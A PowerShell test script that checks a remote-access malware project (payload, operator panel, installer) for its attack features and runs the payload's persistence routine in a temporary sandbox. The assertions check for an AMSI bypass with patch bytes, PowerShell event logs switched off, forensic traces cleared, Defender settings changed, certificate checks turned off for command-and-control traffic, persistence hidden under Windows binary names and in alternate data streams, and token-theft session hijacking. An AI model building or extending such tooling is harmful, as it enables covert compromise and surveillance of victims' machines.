$ErrorActionPreference = 'Stop'
$root = Split-Path -Parent $MyInvocation.MyCommand.Path
$script:fails = 0
$script:warns = 0
function Pass([string]$m) { Write-Host "PASS $m" }
function Fail([string]$m) { Write-Host "FAIL $m"; $script:fails++ }
function Warn([string]$m) { Write-Host "WARN $m"; $script:warns++ }

# 1. parse checks
foreach ($f in 'payload.ps1', 'panel.ps1', 'install.ps1') {
    $t = $null; $e = $null
    [void][Management.Automation.Language.Parser]::ParseFile((Join-Path $root $f), [ref]$t, [ref]$e)
    if ($e.Count -eq 0) { Pass "parse $f" } else { Fail "parse $f ($($e.Count) errors): $($e[0].Message)" }
}

$panelText = Get-Content -Raw -LiteralPath (Join-Path $root 'panel.ps1')
$node = (Get-Command node -ErrorAction SilentlyContinue).Source
if (-not $node) {
    Fail 'node-check: node not found'
} elseif ($panelText -match '(?s)<script>(.*?)</script>') {
    $js = $Matches[1]
    $tmpJs = Join-Path ([IO.Path]::GetTempPath()) ("stealth-js-" + [guid]::NewGuid().ToString('N') + '.js')
    try {
        [IO.File]::WriteAllText($tmpJs, $js)
        $out = & $node --check $tmpJs 2>&1 | Out-String
        if ($LASTEXITCODE -eq 0) { Pass 'node-check panel inline JS' } else { Fail "node-check panel inline JS: $($out.Trim())" }
    } finally {
        Remove-Item -LiteralPath $tmpJs -Force -ErrorAction SilentlyContinue
    }
} else {
    Fail 'node-check: no <script> block in panel.ps1'
}

# 2. payload markers
$payloadPath = Join-Path $root 'payload.ps1'
$payload = Get-Content -Raw -LiteralPath $payloadPath
foreach ($m in '__DEFAULT_C2__', 'Install-Scatter', 'Restore-Scatter', 'Protect-RuntimeFile') {
    if ($payload.Contains($m)) { Pass "marker $m" } else { Fail "marker $m missing" }
}
if ($payload -match '(?m)^\s*function\s+Install-WmiPersist\b') { Pass 'marker Install-WmiPersist' } else { Warn 'marker Install-WmiPersist absent' }

# 2b. hardening assertions (C1-C6 + AMSI patch) — hard requirements
if ($payload.Contains('$script:hdr') -and $payload.Contains('sec-ch-ua')) { Pass 'C1 $script:hdr + sec-ch-ua present' } else { Fail 'C1 $script:hdr / sec-ch-ua missing' }
$hdrSites = ([regex]::Matches($payload, [regex]::Escape('-Headers $script:hdr'))).Count
$callSites = ([regex]::Matches($payload, 'Invoke-RestMethod|Invoke-WebRequest')).Count
if ($hdrSites -gt 0 -and $hdrSites -ge 3 -and $hdrSites -eq $callSites) { Pass "C1 all $hdrSites HTTP call sites pass -Headers `$script:hdr" } else { Fail "C1 header sites=$hdrSites vs call sites=$callSites (need >=3 and equal)" }
if ($payload.Contains('SubmitSamplesConsent 2') -and -not $payload.Contains('SubmitSamplesConsistency')) { Pass 'C2 SubmitSamplesConsent 2 (old typo gone)' } else { Fail 'C2 SubmitSamplesConsent 2 missing or SubmitSamplesConsistency still present' }
if (-not $payload.Contains("-ExclusionProcess 'powershell.exe'")) { Pass 'C3 no powershell.exe process exclusion' } else { Fail 'C3 -ExclusionProcess ''powershell.exe'' still present' }
if ($payload.Contains("set-log 'Windows PowerShell' /e:false") -and $payload.Contains("set-log 'Microsoft-Windows-PowerShell/Operational' /e:false")) { Pass 'C4 wevtutil set-log /e:false both channels' } else { Fail 'C4 set-log /e:false missing for a PowerShell channel' }
if ($payload.Contains('MuiCache') -and $payload.Contains('Microsoft-Windows-Kernel-WMI-Activity/Operational') -and $payload.Contains('DLLHOST')) { Pass 'C5 Clear-Traces: MuiCache + WMI-Activity + prefetch DLLHOST' } else { Fail 'C5 MuiCache / Kernel-WMI-Activity / DLLHOST missing' }
$wrsCount = ([regex]::Matches($payload, 'Write-RtStream')).Count
if ($payload.Contains('function Write-RtStream') -and $wrsCount -ge 4) { Pass "C6 Write-RtStream defined + $wrsCount occurrences (>=4)" } else { Fail "C6 Write-RtStream def/calls wrong (occurrences=$wrsCount)" }
$amsiMatch = [regex]::Match($payload, '(?s)\$amsiCode\s*=\s*.*?FromBase64String\(\(@''\s*(.*?)\s*''@')
if (-not $amsiMatch.Success) {
    Fail 'AMSI: could not extract $amsiCode base64 block from payload'
} else {
    $amsiDec = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String(($amsiMatch.Groups[1].Value -replace '\s', '')))
    if ($amsiDec.Contains('AmsiScanBuffer') -and $amsiDec -match '0xB8,\s*0x57,\s*0x00,\s*0x07,\s*0x80,\s*0xC3') { Pass 'AMSI AmsiScanBuffer hook + E_INVALIDARG patch bytes' } else { Fail 'AMSI decoded C# lacks AmsiScanBuffer or the 0xB8,0x57,0x00,0x07,0x80,0xC3 patch' }
}

# 2c. TLS assertions (opt-in cert validation + panel -Tls) — static text only, no netsh/cert side effects
$installText = Get-Content -Raw -LiteralPath (Join-Path $root 'install.ps1')
$callbackRe = 'ServicePointManager\]::ServerCertificateValidationCallback\s*=\s*\{\s*\$true\s*\}'
$invokeRe = 'Invoke-RestMethod|Invoke-WebRequest'
if ($payload -match $callbackRe) { Pass 'TLS1 payload ServerCertificateValidationCallback = { $true } present' } else { Fail 'TLS1 payload ServerCertificateValidationCallback = { $true } missing' }
$cbMatch = [regex]::Match($payload, $callbackRe)
$invMatch = [regex]::Match($payload, $invokeRe)
if ($cbMatch.Success -and $invMatch.Success -and $cbMatch.Index -lt $invMatch.Index) { Pass 'TLS2 payload callback ordered before first C2 Invoke call' } else { Fail 'TLS2 payload callback missing or ordered after first Invoke call' }
$instCb = [regex]::Match($installText, $callbackRe)
$instInv = [regex]::Match($installText, $invokeRe)
if ($instCb.Success -and $instInv.Success -and $instCb.Index -lt $instInv.Index) { Pass 'TLS3 install.ps1 callback present before first Invoke call' } else { Fail 'TLS3 install.ps1 ServerCertificateValidationCallback missing or after first Invoke call' }
if ($panelText -match '\[switch\]\$Tls') { Pass 'TLS4 panel [switch]$Tls declared' } else { Fail 'TLS4 panel [switch]$Tls missing' }
if ($panelText -match 'netsh http add sslcert' -and $panelText.Contains('8f4b2c1a-5b2c-4d1a-9e3f-0a1b2c3d4e5f')) { Pass 'TLS5 panel netsh http add sslcert + appid GUID' } else { Fail 'TLS5 panel netsh http add sslcert or appid GUID missing' }
if ($panelText.Contains('CN=RuntimePanel')) { Pass 'TLS6 panel cert CN=RuntimePanel referenced' } else { Fail 'TLS6 panel CN=RuntimePanel missing' }
$tlsFallbackIdx = $panelText.LastIndexOf('if (-not $tlsReady) {')
$httpsPrefixIdxs = @([regex]::Matches($panelText, 'Prefixes\.Add\("https://') | ForEach-Object { $_.Index })
$httpPrefixIdx = $panelText.IndexOf('Prefixes.Add("http://+:$Port/")')
if ($tlsFallbackIdx -ge 0 -and $httpPrefixIdx -gt $tlsFallbackIdx -and $httpsPrefixIdxs.Count -gt 0 -and @($httpsPrefixIdxs | Where-Object { $_ -gt $tlsFallbackIdx }).Count -eq 0) {
    Pass 'TLS7 panel defaults to http without -Tls (https prefixes only inside TLS block)'
} else {
    Fail 'TLS7 panel default path not http (https prefix unconditional?)'
}

# 2d. C8 batch assertions — static text only
if ($payload.Contains('__IntervalTimerInstruction') -and $payload.Contains('Get-Random -Maximum 10000')) { Pass 'C8a watchdog interval jittered (55s + rand)' } else { Fail 'C8a watchdog WMI interval not jittered' }
if ($installText -notmatch '\$env:STEALTH_C2\s*=') { Pass 'C8b install does not set $env:STEALTH_C2' } else { Fail 'C8b install.ps1 still assigns $env:STEALTH_C2' }
if (-not $installText.Contains("'Runtime.exe'")) { Pass 'C8c install adds no Runtime.exe process exclusion' } else { Fail 'C8c Runtime.exe process exclusion still added by install' }
$uninstallText = Get-Content -Raw -LiteralPath (Join-Path $root 'uninstall.ps1')
if ($uninstallText.Contains('Runtime\uninstall_out.txt') -and -not $uninstallText.Contains('opencode')) { Pass 'C8d uninstall log off the opencode path' } else { Fail 'C8d uninstall log path still references opencode' }

# 2e. C9 session-hijack batch — static text only
$sessMatch = [regex]::Match($payload, '(?s)\$sessCode\s*=\s*.*?FromBase64String\(@''\s*(.*?)\s*''@')
if (-not $sessMatch.Success) {
    Fail 'S1 could not extract $sessCode base64 block from payload'
} else {
    $sessDec = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String(($sessMatch.Groups[1].Value -replace '\s', '')))
    if ($sessDec.Contains('OpenProcessToken') -and $sessDec.Contains('DuplicateTokenEx') -and $sessDec.Contains('class Session')) { Pass 'S1 Session blob: token steal + impersonate C#' } else { Fail 'S1 Session blob missing OpenProcessToken / DuplicateTokenEx / class Session' }
}
if ($payload.Contains('function Ensure-Session') -and $payload.Contains('function Get-Sessions') -and $payload.Contains('function Hijack-Session') -and $payload.Contains('function Unhijack-Session')) { Pass 'S2 payload session functions' } else { Fail 'S2 payload missing one of Ensure-Session / Get-Sessions / Hijack-Session / Unhijack-Session' }
if ($panelText.Contains('Get-Sessions') -and $panelText.Contains('Hijack-Session') -and $panelText.Contains('Unhijack-Session')) { Pass 'S3 panel session buttons' } else { Fail 'S3 panel missing one of Get-Sessions / Hijack-Session / Unhijack-Session' }

# 3. sandbox scatter test (child process env only; real user dirs untouched)
$sb = Join-Path ([IO.Path]::GetTempPath()) ("stealth-sb-" + [guid]::NewGuid().ToString('N'))
$dummy = $null
$spawned = @()
try {
    $pd = Join-Path $sb 'ProgramData'
    $la = Join-Path $sb 'LocalAppData'
    $ra = Join-Path $sb 'Roaming'
    $win = Join-Path $sb 'Windows'
    foreach ($d in $pd, $la, $ra, $win) { New-Item -ItemType Directory -Force -Path $d | Out-Null }

    $sbPayload = Join-Path $sb 'payload.ps1'
    Copy-Item -LiteralPath $payloadPath -Destination $sbPayload -Force
    $canon = Join-Path $pd 'Runtime'
    New-Item -ItemType Directory -Force -Path $canon | Out-Null
    Copy-Item -LiteralPath $sbPayload -Destination (Join-Path $canon 'Runtime.ps1') -Force
    [IO.File]::WriteAllText((Join-Path $canon 'RuntimeBroker.exe'), 'dummy-exe')
    [IO.File]::WriteAllText((Join-Path $canon 'Runtime.vbs'), 'dummy-vbs')
    $canonHash = (Get-FileHash -LiteralPath (Join-Path $canon 'Runtime.ps1') -Algorithm SHA256).Hash

    $dummy = Start-Process -FilePath 'powershell.exe' -WindowStyle Hidden -PassThru -ArgumentList "-NoProfile -Command `"Start-Sleep 25 # payload.ps1`""
    Start-Sleep -Milliseconds 500

    $psi = New-Object Diagnostics.ProcessStartInfo
    $psi.FileName = 'powershell.exe'
    $psi.Arguments = "-NoProfile -NonInteractive -ExecutionPolicy Bypass -File `"$sbPayload`" -Watch"
    $psi.UseShellExecute = $false
    $psi.CreateNoWindow = $true
    $psi.RedirectStandardOutput = $true
    $psi.RedirectStandardError = $true
    $psi.EnvironmentVariables['ProgramData'] = $pd
    $psi.EnvironmentVariables['LOCALAPPDATA'] = $la
    $psi.EnvironmentVariables['APPDATA'] = $ra
    $isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
    if ($isAdmin) { Warn 'test running elevated: scatter test may also touch real %SystemRoot%\Temp\Runtime (RT5)' }
    $sw = [Diagnostics.Stopwatch]::StartNew()
    $proc = [Diagnostics.Process]::Start($psi)
    $exited = $proc.WaitForExit(20000)
    $sw.Stop()
    if (-not $exited) {
        try { $proc.Kill() } catch {}
        Fail 'scatter -Watch timed out after 20s'
    } elseif ($proc.ExitCode -ne 0) {
        Fail "scatter -Watch exit code $($proc.ExitCode)"
    } else {
        Pass ("scatter -Watch exited in {0:N1}s" -f $sw.Elapsed.TotalSeconds)
    }
    if ($dummy -and -not $dummy.HasExited) { try { $dummy.Kill() } catch {} }
    $dummy = $null
    Start-Sleep -Milliseconds 300

    $spawned = @(Get-CimInstance Win32_Process -Filter "Name='powershell.exe'" | Where-Object { $_.CommandLine -like "*$sb*" -and $_.CommandLine -notlike '*-Watch*' -and $_.ProcessId -ne $PID })
    if ($spawned.Count -eq 0) { Pass 'scatter -Watch spawned no main payload' } else { Warn "scatter -Watch spawned main payload pid(s) $($spawned.ProcessId -join ',')" }

    $targets = @(
        @{ Name = 'RT2'; Dir = (Join-Path $la 'Microsoft\Runtime'); Exe = 'DllHost.exe' },
        @{ Name = 'RT3'; Dir = (Join-Path $ra 'Microsoft\Runtime'); Exe = 'WWAHost.exe' },
        @{ Name = 'RT4'; Dir = (Join-Path $pd 'Microsoft\Windows\Runtime'); Exe = 'taskhostw.exe' }
    )
    foreach ($t in $targets) {
        $rs = Join-Path $t.Dir 'Runtime.ps1'
        $ok = (Test-Path -LiteralPath $rs -PathType Leaf) -and (Test-Path -LiteralPath (Join-Path $t.Dir $t.Exe) -PathType Leaf) -and (Test-Path -LiteralPath (Join-Path $t.Dir 'Runtime.vbs') -PathType Leaf)
        if ($ok -and (Get-FileHash -LiteralPath $rs -Algorithm SHA256).Hash -eq $canonHash) {
            Pass "scatter restore $($t.Name) ($($t.Dir.Substring($sb.Length)))"
        } else {
            Fail "scatter restore $($t.Name) incomplete at $($t.Dir)"
        }
    }

    # T4: functional :Runtime ADS check (best effort; -Watch may skip Install-Persist)
    $canonRuntimePs1 = Join-Path $canon 'Runtime.ps1'
    $rtStreamFound = $false
    foreach ($cand in @($canonRuntimePs1, (Join-Path $la 'Microsoft\Runtime\Runtime.ps1'), (Join-Path $ra 'Microsoft\Runtime\Runtime.ps1'), (Join-Path $pd 'Microsoft\Windows\Runtime\Runtime.ps1'))) {
        if (Test-Path -LiteralPath $cand -PathType Leaf) {
            $streamInfo = Get-Item -LiteralPath $cand -Stream Runtime -Force -ErrorAction SilentlyContinue
            if ($streamInfo) { $rtStreamFound = $true; break }
        }
    }
    if ($rtStreamFound) { Pass 'ADS :Runtime stream written in sandbox' } else { Warn 'ADS :Runtime stream not found (-Watch path may skip Install-Persist)' }
} catch {
    Fail "sandbox scatter test error: $($_.Exception.Message)"
} finally {
    if ($dummy -and -not $dummy.HasExited) { try { $dummy.Kill() } catch {} }
    foreach ($p in $spawned) { try { Stop-Process -Id $p.ProcessId -Force -ErrorAction SilentlyContinue } catch {} }
    Start-Sleep -Milliseconds 200
    Get-CimInstance Win32_Process -Filter "Name='powershell.exe'" | Where-Object { $_.CommandLine -like "*$sb*" } | ForEach-Object { try { Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue } catch {} }
    if (Test-Path -LiteralPath $sb) {
        & attrib -h -s -r "$sb\*" /s /d 2>$null | Out-Null
        Remove-Item -LiteralPath $sb -Recurse -Force -ErrorAction SilentlyContinue
    }
    if (Test-Path -LiteralPath $sb) { Write-Host "WARN sandbox cleanup leftover: $sb" }
}

# 4. ADS / registry / Active Setup markers
$opt = @(
    @{ Name = 'ADS marker'; Pattern = 'Write-RtStream|:Runtime|Zone\.Identifier|AlternateDataStream|-Stream\s|:\$DATA' },
    @{ Name = 'registry stash/Run'; Pattern = 'CurrentVersion\\Runtime|CurrentVersion\\Run' },
    @{ Name = 'Active Setup'; Pattern = 'Active Setup' }
)
foreach ($o in $opt) {
    if ($payload -match $o.Pattern) { Pass $o.Name } else { Warn "$($o.Name) absent" }
}

Write-Host ("RESULT fails={0} warns={1}" -f $script:fails, $script:warns)
if ($script:fails -gt 0) { exit 1 } else { exit 0 }
